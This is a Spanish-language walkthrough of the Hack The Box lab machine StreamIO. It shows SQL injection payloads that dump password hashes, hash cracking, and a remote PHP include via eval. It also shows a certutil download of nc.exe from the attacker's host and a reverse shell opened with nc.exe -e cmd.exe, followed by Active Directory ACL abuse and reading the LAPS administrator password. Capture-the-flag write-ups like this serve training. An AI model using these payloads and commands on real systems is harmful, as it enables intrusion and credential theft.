---
hidden: true
icon: microsoft
---

# StreamIO

{% embed url="https://app.hackthebox.com/machines/StreamIO" %}

{% hint style="warning" %}
Skills

*
{% endhint %}

## Reconnaissance

vamos a orgnaizar todo&#x20;

```bash
mkt () {
	mkdir -p nmap content exploits scripts
}

ping -c 1 10.129.11.121
```

<figure><img src="../../.gitbook/assets/image (2204).png" alt=""><figcaption></figcaption></figure>

vamos con el scan de nmap

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.11.121 -oG allPorts
```

hay todos estos puertos&#x20;

> 53,80,88,135,139,389,443,445,464,593,636,3268,3269,5985,9389,49667,49677,49678,49709

<figure><img src="../../.gitbook/assets/image (2205).png" alt=""><figcaption></figcaption></figure>

vamos a escanear las version de los puertos

```bash
nmap -sCV -p53,80,88,135,139,389,443,445,464,593,636,3268,3269,5985,9389,49667,49677,49678,49709 10.129.11.121 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (2206).png" alt=""><figcaption></figcaption></figure>

vemos que el dominio es stresmIO watch.streamIO.htb lo ponemos en el etc hosts

```bash
echo '10.129.11.121 streamIO.htb watch.streamIO.htb' >> /etc/hosts 
```

vamos a enumerar usauriso con kerbrute&#x20;

```bash
kerbrute userenum --domain "streamIO.htb" --dc 10.129.11.121 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

y nos encuentra a&#x20;

* martin&#x20;
* administrator

<figure><img src="../../.gitbook/assets/image (2207).png" alt=""><figcaption></figcaption></figure>

en el dominio principal tenemos esto y podemos enumerar 4 usarios&#x20;

```bash
barry
oliver
samantha
Johan
```

<figure><img src="../../.gitbook/assets/image (2212).png" alt=""><figcaption></figcaption></figure>

nos podemos crear una cuenta

<figure><img src="../../.gitbook/assets/image (2211).png" alt=""><figcaption></figcaption></figure>

si hacemos fuzzing vemos que hay una carpeta admin

<figure><img src="../../.gitbook/assets/image (2213).png" alt=""><figcaption></figcaption></figure>

pero admin pone forbidden&#x20;

<figure><img src="../../.gitbook/assets/image (2214).png" alt=""><figcaption></figcaption></figure>

y si hacemos fuzzing a dmin&#x20;

```bash
gobuster dir -w `fzf-wordlists` -u https://streamio.htb/admin/ -x php -t 100 -k
```

VEMOS QUE Hay master.php

y este nos pone "Only accessable through includes"

<figure><img src="../../.gitbook/assets/image (2215).png" alt=""><figcaption></figcaption></figure>

en el peurto 443 tenemos el subdominio watch stresamio.htb y  es php

<figure><img src="../../.gitbook/assets/image (2209).png" alt=""><figcaption></figcaption></figure>

vamos a hacer fuzzing&#x20;

```bash
gobuster dir -w `fzf-wordlists` -u https://watch.streamio.htb/ -x php,aspx,asp -t 100 -k
```

y hay las paginas&#x20;

* search.php
* index.php
* blocked.php
* static

vemos que hay un campo de busqueda que si ponemos o intentamos inyecciones sql nos bloquea&#x20;

```bash
q=' or 1=1-- 
```

<figure><img src="../../.gitbook/assets/image (2210).png" alt=""><figcaption></figcaption></figure>

peer otambien vemos que si ponemso esto el content lenght es mucho mayor y es vulm&#x20;

```bash
q=' AND 1=1-- -
```

vemos que con union podemos sqli

```bash
q=test ' union select 1,2,3,4,5,6-- -
```

<figure><img src="../../.gitbook/assets/image (2216).png" alt=""><figcaption></figcaption></figure>

vamos a listar el nombre de las db

```bash
q=test ' union select 1,table_name,3,4,5,6 from information_schema.tables-- -
```

y vemos que hay movies y users

<figure><img src="../../.gitbook/assets/image (2217).png" alt=""><figcaption></figcaption></figure>

ahora vmaos a enumerar las columans

{% code overflow="wrap" %}
```bash
test ' union select 1,column_name,3,4,5,6 from information_schema.columns where table_name='users'-- -
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2218).png" alt=""><figcaption></figcaption></figure>

y vamos a recuperar las columans username y password

{% code overflow="wrap" %}
```bash
q=test ' union select 1,CONCAT(username, ':', password),3,4,5,6 from users-- -
```
{% endcode %}

> admin:21232f297a57a5a743894a0e4a801fc3\
> admin:665a50ac9eaa781e4f7f04199db97a11\
> Alexendra:1c2b3d8270321140e5153f6637d3ee53\
> Austin:0049ac57646627b8d7aeaccf8b6a936f\
> Barbra:3961548825e3e21df5646cafe11c6c76\
> Barry:54c88b2dbd7b1a84012fabc1a4c73415\
> Baxter:22ee218331afd081b0dcd8115284bae3\
> Bruno:2a4e2cf22dd8fcb45adcb91be1e22ae8\
> Carmon:35394484d89fcfdb3c5e447fe749d213\
> Clara:ef8f3d30a856cf166fb8215aca93e9ff\
> Diablo:ec33265e5fc8c2f1b0c137bb7b3632b5\
> Garfield:8097cedd612cc37c29db152b6e9edbd3\
> Gloria:0cfaaaafb559f081df2befbe66686de0\
> James:c660060492d9edcaa8332d89c99c9239\
> jordan:d260f305c592cba248a56bbb1bf6444f\
> Juliette:6dcd87740abb64edfa36d170f0d5450d\
> Lauren:08344b85b329d7efd611b7a7743e8a09\
> Lenord:ee0b8a0937abd60c2882eacb2f8dc49f\
> Lucifer:7df45a9e3de3863807c026ba48e55fb3\
> Michelle:b83439b16f844bd6ffe35c02fe21b3c0\
> Oliver:fd78db29173a5cf701bd69027cb9bf6b\
> Robert:f03b910e2bd0313a23fdd7575f34a694\
> Robin:dc332fb5576e9631c9dae83f194f8e70\
> Sabrina:f87d3c0d6c8fd686aacc6627f1f493a5\
> Samantha:083ffae904143c4796e464dac33c1f7d\
> Stan:384463526d288edcc95fc3701e523bc7\
> Thane:3577c47eb1e12c8ba021611e1280753c\
> Theodore:925e5408ecb67aea449373d668b7359e\
> Victor:bf55e15b119860a6e6b5a164377da719\
> Victoria:b22abb47a02b52d5dfa27fb0b534f693\
> William:d62be0dc82071bccc1322d64ec5b6c51\
> yoshihide:b779ba15cedfd22a023c4d8bcf5f2332

<figure><img src="../../.gitbook/assets/image (2219).png" alt=""><figcaption></figcaption></figure>

y vamos a cracrear los hashes con john

{% code overflow="wrap" %}
```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
{% endcode %}

y tenemos todas estas passswords&#x20;

> highschoolmusical (?)\
> admin (?)\
> physics69i (?)\
> paddpadd (?)\
> 66boysandgirls.. (?)\
> %$clara (?)\
> $monique$1991$ (?)\
> $hadoW (?)\
> $3xybitch (?)\
> \##123a8j8w5123## (?)\
> !?Love?!123 (?)\
> !5psycho8! (?)\
> !!sabrina$

<figure><img src="../../.gitbook/assets/image (2220).png" alt=""><figcaption></figcaption></figure>

vamos a hacer brute force y encontramos un 302 found&#x20;

* username=yoshihide\&password=66boysandgirls..

<figure><img src="../../.gitbook/assets/image (2221).png" alt=""><figcaption></figcaption></figure>

y en el panel de admin&#x20;

<figure><img src="../../.gitbook/assets/image (2222).png" alt=""><figcaption></figcaption></figure>

vamos a hacer fuz de parametros&#x20;

{% code overflow="wrap" %}
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u "https://streamio.htb/admin/index.php?FUZZ=1" -H "Cookie: PHPSESSID=laaliim7k3sqd771le4ijulce9" -fs 1678
```
{% endcode %}

y encontramos el parametro debug&#x20;

<figure><img src="../../.gitbook/assets/image (2223).png" alt=""><figcaption></figcaption></figure>

en este parametro pomeos poner warappers y lleer archivos&#x20;

{% code overflow="wrap" %}
```bash
php://filter/convert.base64-encode/resource=C:/Windows/System32/drivers/etc/hosts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2224).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2225).png" alt=""><figcaption></figcaption></figure>

en el index.php recuperamos un suaario y contraseña

<figure><img src="../../.gitbook/assets/image (2226).png" alt=""><figcaption></figcaption></figure>

* db\_admin
* B1@hx31234567890

evamos a recuperar el master.php

{% code overflow="wrap" %}
```bash
?debug=php://filter/convert.base64-encode/resource=master.php
```
{% endcode %}

hay este contenido&#x20;

{% code overflow="wrap" %}
```php
�yr<h1>Movie managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
if(isset($_POST['movie_id']))
{
$query = "delete from movies where id = ".$_POST['movie_id'];
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
}
$query = "select * from movies order by movie";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['movie']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST" action="?movie=">
                                <input type="hidden" name="movie_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<h1>Staff managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
$query = "select * from users where is_staff = 1 ";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
if(isset($_POST['staff_id']))
{
?>
<div class="alert alert-success"> Message sent to administrator</div>
<?php
}
$query = "select * from users where is_staff = 1";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['username']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST">
                                <input type="hidden" name="staff_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<h1>User managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
if(isset($_POST['user_id']))
{
$query = "delete from users where is_staff = 0 and id = ".$_POST['user_id'];
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
}
$query = "select * from users where is_staff = 0";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['username']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST">
                                <input type="hidden" name="user_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<form method="POST">
<input name="include" hidden>
</form>
<?php
if(isset($_POST['include']))
{
if($_POST['include'] !== "index.php" ) 
eval(file_get_contents($_POST['include']));
else
echo(" ---- ERROR ---- ");
}
?>
```
{% endcode %}

y vemos qeue hace u nicnlude con eval

{% code overflow="wrap" %}
```bash
eval(file_get_contents($_POST['include']));
```
{% endcode %}

vamos a enciar esto por post

{% code overflow="wrap" %}
```bash
POST /admin/index.php?debug=master.php HTTP/2
Host: streamio.htb
Cookie: PHPSESSID=laaliim7k3sqd771le4ijulce9
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:159.0) Gecko/20100101 Firefox/159.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

include=http://10.10.15.2/testing
```
{% endcode %}

nos llega la peticion&#x20;

<figure><img src="../../.gitbook/assets/image (2228).png" alt=""><figcaption></figcaption></figure>

vamos a cargar un arcgivo php&#x20;

{% code overflow="wrap" %}
```php
system("ipconfig");
```
{% endcode %}

y cargmaos el arcgivo

{% code overflow="wrap" %}
```bash
include=http://10.10.15.2/cmd.php
```
{% endcode %}

y nos lo carga y el ip config sale reflejado&#x20;

<figure><img src="../../.gitbook/assets/image (2229).png" alt=""><figcaption></figcaption></figure>

vamos a exeuctar una revershell vamos a subir el nc.exe&#x20;

{% code overflow="wrap" %}
```bash
cp /usr/share/seclists/Web-Shells/FuzzDB/nc.exe .
```
{% endcode %}

vamos a hacer que ecute este comando&#x20;

vamos a coger una ruta donde podamos escribir en el sistema por exmeplo esta&#x20;

```bash
C:\Windows\System32\spool\drivers\color
```

{% embed url="https://github.com/api0cradle/UltimateAppLockerByPassList/blob/master/Generic-AppLockerbypasses.md" %}

{% code overflow="wrap" %}
```bash
system("certutil.exe -urlcache -split -f \"http://10.10.15.2:8000/nc.exe\" \"C:\\Windows\\System32\\spool\\drivers\\color\\nc.exe\"");
```
{% endcode %}

nos ponemos en escucha

{% code overflow="wrap" %}
```bash
python3 -m http.server 8000
```
{% endcode %}

lo recuepera el codigo php y llo pone en la ruta&#x20;

<figure><img src="../../.gitbook/assets/image (2231).png" alt=""><figcaption></figcaption></figure>

y ahora nos hacmeos un codigo de revershell.php

{% code overflow="wrap" %}
```bash
system("C:\\Windows\\System32\\spool\\drivers\\color\\nc.exe -e cmd.exe 10.10.15.2 4444");
```
{% endcode %}

nos ponemos en escucha

{% code overflow="wrap" %}
```bash
nc -nvlp 4444
```
{% endcode %}

y tenemos acceso a la vm

<figure><img src="../../.gitbook/assets/image (2236).png" alt=""><figcaption></figcaption></figure>

ahora vemos a verlos puertos internos del sistema&#x20;

{% code overflow="wrap" %}
```bash
chisel server --port 9999 --reverse
```
{% endcode %}

{% code overflow="wrap" %}
```bash
.\chisel.exe client http://10.10.15.2:9999 R:11433:127.0.0.1:1433
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2237).png" alt=""><figcaption></figcaption></figure>

y nos conectmaos&#x20;

{% code overflow="wrap" %}
```bash
mssqlclient.py db_admin@127.0.0.1 -p 11433
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2243).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar las db y veos que hay una de backup

{% code overflow="wrap" %}
```bash
SELECT name FROM sys.databases;
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2245).png" alt=""><figcaption></figcaption></figure>

nos conectamos y enumeraos los usuarios

{% code overflow="wrap" %}
```bash
use streamio_backup;
```
{% endcode %}

enumeramos las tablas

{% code overflow="wrap" %}
```bash
SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;
```
{% endcode %}

y luego enumeramos el contenidod

> nikk37:389d14cb8e4e9b94b137deb1caf0612a\
> yoshihide:b779ba15cedfd22a023c4d8bcf5f2332\
> James:c660060492d9edcaa8332d89c99c9239\
> Theodore:925e5408ecb67aea449373d668b7359e\
> Samantha:083ffae904143c4796e464dac33c1f7d\
> Lauren:08344b85b329d7efd611b7a7743e8a09\
> William:d62be0dc82071bccc1322d64ec5b6c51\
> Sabrina:f87d3c0d6c8fd686aacc6627f1f493a5

<figure><img src="../../.gitbook/assets/image (2253).png" alt=""><figcaption></figcaption></figure>

crackeamostodo con john&#x20;

{% code overflow="wrap" %}
```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2259).png" alt=""><figcaption></figcaption></figure>

y nos enceuntra el usuario nikk37 con lacontraseña : get\_dem\_girls2@yahoo.com

y en lacaprtea users vemos que exsite

<figure><img src="../../.gitbook/assets/image (2264).png" alt=""><figcaption></figcaption></figure>

las credneciales son correctas y nos conectmaos como el y cosnegumos la flag de users.txt

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
nxc winrm 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
evil-winrm -i 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2266).png" alt=""><figcaption></figcaption></figure>



lanzamos lean peas

nos detecta esto Firefox stores encrypted passwords in logins.json and the decryption key in key4.db. This tool:

{% code overflow="wrap" %}
```
Firefox credentials file exists at C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\key4.db
    Firefox credentials file exists at C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\logins.json
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2269).png" alt=""><figcaption></figcaption></figure>

paradecrypr vamos a installar

{% embed url="https://github.com/lclevy/firepwd" %}

y descargmaos todo el dossier y descriptamos&#x20;

{% code overflow="wrap" %}
```bash
python3 firepwd.py -d /workspace/exploits/decrypt/Profiles/br53rxeg.default-release/
```
{% endcode %}

recuepramos las creds que te conectan a slack.streamio.htb

> admin:JDg0dd1s@d0p3cr3@t0r\
> nikk37:n1kk1sd0p3t00:)\
> yoshihide:paddpadd@12\
> JDgodd:password@12

<figure><img src="../../.gitbook/assets/image (2270).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar con nxc a ver si perftene a alguien esa contra&#x20;

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.144 -u users_dc -p passwords_v2 --continue-on-success
```
{% endcode %}

y es de JDgodd

* JDgodd
* JDg0dd1s@d0p3cr3@t0r

<figure><img src="../../.gitbook/assets/image (2271).png" alt=""><figcaption></figcaption></figure>

vamos a hacer un bloddhound

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'JDgodd' -p 'JDg0dd1s@d0p3cr3@t0r' -d streamio.htb -dc streamio.htb -ns 10.129.11.144 -c All --zip
```
{% endcode %}

vemos que nuestro usario tiene derecho a write owner el grupo core\_staff

<figure><img src="../../.gitbook/assets/image (2272).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
owneredit.py -action write -new-owner 'JDgodd' -target 'CORE STAFF' 'streamio.htb'/'JDgodd':'JDg0dd1s@d0p3cr3@t0r'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2279).png" alt=""><figcaption></figcaption></figure>

Modifying the rights

To abuse ownership of a group object, you may grant yourself the AddMember permission.

Impacket's dacledit can be used for that purpose (cf. "grant rights" reference for the link).

{% code overflow="wrap" %}
```bash
dacledit.py -action write -principal 'JDgodd' -rights FullControl -target 'CORE STAFF' 'streamio.htb'/'JDgodd':'JDg0dd1s@d0p3cr3@t0r'
```
{% endcode %}

y nos añadimos al grupo&#x20;

{% code overflow="wrap" %}
```bash
net rpc group addmem "CORE STAFF" "JDgodd" -U "streamio.htb"/"JDgodd"%"JDg0dd1s@d0p3cr3@t0r" -S "10.129.11.144" 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2285).png" alt=""><figcaption></figcaption></figure>

y vemos ahro a que pertenecemos a este grupo

{% code overflow="wrap" %}
```bash
net user JDgodd
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2286).png" alt=""><figcaption></figcaption></figure>

vemos que este grupo puede read laps password

<figure><img src="../../.gitbook/assets/image (2287).png" alt=""><figcaption></figcaption></figure>

pour exploit&#x20;

{% embed url="https://www.thehacker.recipes/ad/movement/dacl/readlapspassword" %}

{% code overflow="wrap" %}
```bash
pyLAPS.py --action get -d "streamio.htb" -u "JDgodd" -p "JDg0dd1s@d0p3cr3@t0r" --dc-ip "10.129.11.144"
```
{% endcode %}

we recover the administrator password 'NR/v27+3&8h8w\['

<figure><img src="../../.gitbook/assets/image (2288).png" alt=""><figcaption></figcaption></figure>

y nos conecmos&#x20;

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.144 -u Administrator -p 'NR/v27+3&8h8w['
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2289).png" alt=""><figcaption></figcaption></figure>
